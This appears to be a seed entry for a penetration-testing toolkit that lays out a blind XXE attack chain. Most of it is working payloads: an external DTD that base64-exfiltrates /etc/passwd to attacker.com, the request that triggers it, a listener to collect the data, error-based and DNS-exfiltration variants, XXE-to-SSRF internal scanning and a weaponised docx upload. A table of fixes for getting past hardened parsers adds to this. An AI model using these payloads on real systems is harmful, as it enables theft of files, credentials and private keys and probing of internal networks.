# [Seed] XXE Blind Injection OOB → Exfiltrate /etc/passwd and Internal Network Probing

## Scenario category
Penetration testing / web vulnerability exploitation

## Objective overview
A web endpoint accepts an XML request body (SOAP / uploaded docx parsing / a custom API) and does not echo content back (i.e. "blind XXE"). Use external DTD + parameter entity tricks to exfiltrate target files to the attacker server.

## Full execution chain

1. Probe points
   - any Content-Type containing `xml` / `soap` / uploaded docx/xlsx/pptx (containing XML) / SVG
   - after injecting the test payload, observe the response: errors / timing / OOB callback
2. First try the simple XXE with output
   ```xml
   <?xml version="1.0"?>
   <!DOCTYPE r [<!ENTITY x SYSTEM "file:///etc/passwd">]>
   <r>&x;</r>
   ```
3. No output but OOB works → use an external DTD
   - host evil.dtd on your own VPS
   - trigger the server to load it and exfiltrate
4. OOB does not work either → check whether error-based / blind boolean can be used
5. After obtaining /etc/passwd, expand the surface:
   - internal port scanning (XXE → SSRF)
   - read application configuration files (database passwords / private keys)
   - trigger SSRF against cloud metadata → see seed-006

## Pitfalls encountered

| Problem | Cause | Solution | Time spent |
|------|------|---------|------|
| Direct SYSTEM "file://" returns an error | the parser disables ENTITY references | switch to parameter entity (%) nesting | 30min |
| The file contains `<` `>` `&`, which breaks DTD parsing | the XML spec forbids special characters inside parameter entities | wrap it with `php://filter` base64 | 40min |
| OOB server on port 80 receives a callback but the payload is not assembled properly | wrong DTD nesting depth | compare strictly against the OOB template (outer + inner) | 1h |
| The file is read but only halfway | XML limits the entity length (XML_MAX_TOKEN_BYTES) | read in chunks + offset | 1h |
| Internal SSRF returns connection refused everywhere | no internal services are open on the application's subnet | try localhost / 127.0.0.1 / internal service names (K8s) | 30min |
| The Java application cannot be attacked | the default Java XML parser disables SYSTEM | try the `jar:` protocol / or a different SOAP endpoint may use an older Apache Xerces version | several hours |

## Toolchain findings

- **XXEinjector** automated XXE exploitation (Ruby)
- **Burp Collaborator** / **interactsh** are essential for OOB
- **dnslog.cn / oast.online** DNS-only OOB for China/international use
- For upload scenarios: **docx is zip + xml**, so modifying word/document.xml and re-zipping allows injection
- The **payloads-all-the-things** XXE chapter is the most complete cheatsheet

## Key code/commands

Standard two-layer OOB DTD (with base64 file exfiltration):

**evil.dtd (placed on the attacker VPS)**:

```xml
<!ENTITY % file SYSTEM "php://filter/convert.base64-encode/resource=/etc/passwd">
<!ENTITY % all "<!ENTITY &#x25; send SYSTEM 'http://attacker.com:8000/exfil?d=%file;'>">
%all;
```

**Target request body**:

```xml
<?xml version="1.0"?>
<!DOCTYPE r [
  <!ENTITY % remote SYSTEM "http://attacker.com:8000/evil.dtd">
  %remote;
  %send;
]>
<r>any</r>
```

**Attacker starts an HTTP service to collect data**:

```bash
python3 -m http.server 8000
# receive GET /exfil?d=cm9vdDp4OjA6MDpyb290Oi9yb290Oi9iaW4vYmFzaAo...
echo 'cm9vdDp4OjA6MDpyb290Oi9yb290Oi9iaW4vYmFzaAo=' | base64 -d
# → root:x:0:0:root:/root:/bin/bash
```

XXE → SSRF internal network scanning:

```xml
<!DOCTYPE r [<!ENTITY x SYSTEM "http://172.16.0.10:8080/admin">]>
<r>&x;</r>
```

Error-based echo — make the XML parser return content in the error message:

```xml
<!DOCTYPE r [
  <!ENTITY % file SYSTEM "file:///etc/passwd">
  <!ENTITY % eval "<!ENTITY &#x25; error SYSTEM 'file:///nonexistent/%file;'>">
  %eval;
  %error;
]>
<r>x</r>
```

**docx upload XXE** (many document-processing applications are affected):

```bash
unzip target.docx -d unpacked/
# edit unpacked/word/document.xml and change the beginning to:
# <?xml version="1.0"?>
# <!DOCTYPE w:document [...XXE payload...]>
zip -r evil.docx unpacked/*
# upload evil.docx
```

## Improvement suggestions for this package

- `pentest-tools/references/web-attack-cheatsheet.md` should have a complete XXE chapter (OOB / error / blind / docx upload / svg)
- Add interactsh-client to the bootstrap manifest (if not already)
- routing already includes XXE, but recommend explicitly adding an "XXE OOB exfiltration" route

## Reusable patterns/script snippets

**XXE type decision tree**:

```text
Output echoed        → direct SYSTEM "file://" works
Errors echoed        → error-based payload (two levels of nesting + deliberately fail parsing)
No output at all     → standard two-layer OOB DTD (DNS / HTTP)
DNS works, HTTP does not → use DNS exfil (base32-encode into a subdomain)
```

**XXE protocol list (test per parser)**:

```text
file://          → read local files (most common)
http://, https:// → SSRF
ftp://           → older Java versions also support it
gopher://        → very few PHP parsers
expect://        → command execution when PHP has the expect extension installed
jar://           → Java extracts a file from a remote jar
netdoc://        → older Java alternative to file://
```

**DNS exfil (weakest channel)**:

```xml
<!ENTITY % file SYSTEM "file:///etc/hostname">
<!ENTITY % eval "<!ENTITY &#x25; ext SYSTEM 'http://%file;.attacker.com/x'>">
%eval;
%ext;
<!-- the DNS log receives hostname.attacker.com -->
```

## Evolution actions
- [ ] Add a complete XXE chapter to web-attack-cheatsheet.md
- [ ] Check interactsh-client in bootstrap-manifest
- [x] routing already includes an XXE entry point

## Environment info
- Attacker VPS (public IP, ports 80/8000/53 open)
- Target: any web app accepting XML input (PHP/Java/Python lxml/.NET are all affected)
- OOB: interactsh / dnslog.cn / self-hosted DNS

## Redaction requirements
This entry is seed data, written based on public web exploitation patterns, and does not involve any real production target. All domains/IPs are placeholders.
